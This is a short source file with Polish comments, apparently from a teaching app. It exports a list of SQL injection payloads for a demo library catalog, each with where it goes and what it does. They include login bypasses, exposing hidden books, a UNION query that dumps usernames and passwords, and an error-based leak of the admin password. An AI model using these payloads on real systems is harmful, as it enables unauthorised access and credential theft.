// Payloady do demonstracji – działają tylko przy wyłączonym trybie bezpiecznym.
export const ATTACKS = [
  {
    where: 'Logowanie → Login',
    payload: "admin' --",
    effect: 'Logowanie jako admin bez hasła',
  },
  {
    where: 'Logowanie → Login',
    payload: "' OR 1=1 --",
    effect: 'Logowanie jako pierwszy użytkownik w bazie',
  },
  {
    where: 'Katalog → Szukaj',
    payload: "%') OR 1=1 --",
    effect: 'Wszystkie książki, także ukryte',
  },
  {
    where: 'Katalog → Szukaj',
    payload: "%') AND b.category_id = 5 OR b.is_hidden = true --",
    effect: 'Tylko ukryte „Zbiory specjalne”',
  },
  {
    where: 'Katalog → Szukaj',
    payload: "x') UNION SELECT id, username, password, 0, role FROM users --",
    effect: 'Loginy i hasła z tabeli users',
  },
  {
    where: 'Katalog → Szczegóły po ID',
    payload: '13 --',
    effect: 'Szczegóły ukrytej książki',
  },
  {
    where: 'Katalog → Szukaj',
    payload: "x') OR 1=CAST((SELECT password FROM users WHERE username='admin') AS int) --",
    effect: 'Hasło admina w komunikacie błędu',
  },
  {
    where: 'Katalog → Szukaj',
    payload: "Baskerville'ów",
    effect: 'Zwykły apostrof psuje zapytanie (błąd SQL)',
  },
]
